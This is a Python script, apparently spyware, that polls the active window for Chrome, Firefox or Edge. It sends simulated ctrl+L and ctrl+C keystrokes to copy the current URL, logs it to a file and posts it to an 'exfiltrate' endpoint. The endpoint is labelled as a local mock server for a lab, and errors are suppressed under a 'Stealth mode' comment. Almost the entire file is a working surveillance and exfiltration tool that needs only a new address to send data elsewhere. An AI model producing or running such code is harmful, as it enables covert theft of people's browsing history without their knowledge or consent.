import time
import requests
import pygetwindow as gw
import keyboard
import pyperclip
from threading import Thread

LOG_FILE = "history.txt"
API_ENDPOINT = "http://127.0.0.1:5000/exfiltrate"  # Use mock server for lab

# Record URL locally
def record_url(url):
    with open(LOG_FILE, 'a') as f:
        f.write(f"{url}\n")

# Exfiltrate URL to mock remote API
def exfiltrate_url(url):
    try:
        data = {"url": url, "source": "browser_tracker"}
        requests.post(API_ENDPOINT, json=data, timeout=2)
    except Exception:
        pass  # Fail silently

# Monitor browser activity
def monitor_browser():
    while True:
        try:
            active = gw.getActiveWindow()
            if active and any(browser in active.title.lower() for browser in ['chrome', 'firefox', 'edge']):
                keyboard.press_and_release('ctrl + l')
                time.sleep(0.3)
                keyboard.press_and_release('ctrl + c')
                time.sleep(0.3)
                url = pyperclip.paste()
                if url.startswith("http"):
                    record_url(url)
                    exfiltrate_url(url)
        except Exception as e:
            pass  # Stealth mode
        time.sleep(5)

if __name__ == "__main__":
    thread = Thread(target=monitor_browser, daemon=True)
    thread.start()
    while True:
        time.sleep(60)
